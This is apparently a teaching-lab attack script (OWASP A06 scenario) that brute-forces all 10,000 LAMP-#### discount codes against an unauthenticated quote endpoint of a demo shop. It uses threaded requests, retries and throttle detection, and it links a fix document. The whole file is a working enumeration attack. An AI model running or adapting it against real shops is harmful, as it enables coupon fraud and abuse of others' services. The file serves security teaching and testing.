#!/bin/sh
# Scenario 06 - A06 Insecure Design: discount-code guessing.
#
# POST /api/cart/quote tells anyone, without logging in, whether a discount code
# is valid, with no rate limit and no lock-out. The codes follow the guessable
# pattern LAMP-####, so the whole space can be enumerated automatically. This
# script brute-forces all 10000 candidates and prints the working codes.
# Targets only this demo shop.
#
# A WAF or bot defence in front of the shop may reset, refuse or block some of
# these requests. The script is built to show that: it retries connection
# errors a few times, counts every outcome, and reports whether the run was
# throttled instead of crashing on the first dropped connection.
#
# Usage: scenarios/06_discount_guessing.sh [base-url]
#        base-url defaults to http://127.0.0.1:8080
set -eu

BASE="${1:-http://127.0.0.1:8080}"
echo "Target: $BASE"
echo "Brute-forcing the LAMP-#### pattern (10000 candidates), unauthenticated,"
echo "against POST /api/cart/quote ..."
echo

python3 -I - "$BASE" <<'PY'
import http.client, json, socket, sys, time
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlsplit

u = urlsplit(sys.argv[1])
host, port = u.hostname, u.port or 80
cart = {"items": [{"product_id": 1, "quantity": 1}]}

TOTAL = 10000
MAX_RETRIES = 3          # per code, connection errors only
RETRY_PAUSE = 0.2        # seconds between connection retries
WORKERS = 8
# Early-stop guard: after this many results, give up if most got no usable
# answer -- a sign the shop is behind a throttle that this script will not beat.
SAMPLE = 300

retries = [0] * TOTAL    # connection retries used, one slot per worker-safe index


def probe(n):
    """Return (code, outcome, discount) for one candidate.

    outcome is one of: "valid", "invalid", "blocked", "no_answer".
    A connection error is retried up to MAX_RETRIES times; an HTTP response,
    whatever its status, is never retried.
    """
    code = "LAMP-%04d" % n
    for attempt in range(MAX_RETRIES + 1):
        conn = http.client.HTTPConnection(host, port, timeout=10)
        try:
            conn.request("POST", "/api/cart/quote",
                         json.dumps({**cart, "discount_code": code}),
                         {"Content-Type": "application/json"})
            response = conn.getresponse()
            status = response.status
            body = response.read()
        except (ConnectionError, socket.timeout, TimeoutError, OSError):
            # Connection-level failure: reset, refused, timed out. Retry.
            if attempt < MAX_RETRIES:
                retries[n] += 1
                time.sleep(RETRY_PAUSE)
                continue
            return code, "no_answer", None
        finally:
            conn.close()
        # We have an HTTP response. Classify it; never retry it.
        try:
            data = json.loads(body)
        except ValueError:
            return code, "blocked", None   # e.g. an HTML block page
        if status == 200 and isinstance(data, dict) and data.get("discount_code"):
            return code, "valid", (data["discount_cents"], data["subtotal_cents"])
        if status == 400 and isinstance(data, dict) and data.get("error") == "discount_invalid":
            return code, "invalid", None
        return code, "blocked", None       # 403, 429, or any other answer


counts = {"valid": 0, "invalid": 0, "blocked": 0, "no_answer": 0}
found = []
start = time.time()
stopped_early = False
done = 0

with ThreadPoolExecutor(max_workers=WORKERS) as pool:
    for code, outcome, discount in pool.map(probe, range(TOTAL)):
        counts[outcome] += 1
        done += 1
        if outcome == "valid":
            found.append((code, *discount))
        # Give up if the first sample is mostly unusable (throttled or blocked).
        if done == SAMPLE and (counts["no_answer"] + counts["blocked"]) > SAMPLE // 2:
            stopped_early = True
            break

elapsed = time.time() - start
answered = counts["valid"] + counts["invalid"]
connection_retries = sum(retries)

if stopped_early:
    print("Stopped after %d of %d requests: most got no usable answer." % (done, TOTAL))
    print("The shop appears to be throttling or blocking this enumeration.\n")

print("Processed %d of %d codes in %.1fs." % (done, TOTAL, elapsed))
print("  answered (valid or invalid):   %d" % answered)
print("  connection errors retried:     %d" % connection_retries)
print("  no answer (after %d retries):   %d" % (MAX_RETRIES, counts["no_answer"]))
print("  blocked or unexpected:         %d" % counts["blocked"])

if counts["no_answer"] == 0 and counts["blocked"] == 0:
    print("  -> no throttling: every request got a clean answer.")
else:
    print("  -> the run was throttled or blocked, not clean.")

print("\nWorking codes recovered:")
if found:
    for code, cents, subtotal in sorted(found):
        pct = round(cents * 100 / subtotal)
        print("  %-10s  %2d%% off  (saves %d.%02d EUR on this cart)" % (code, pct, cents // 100, cents % 100))
else:
    print("  none")
PY
echo
echo "Done. See docs/scenarios/06-discount-code-guessing.en.md for how this would be fixed."
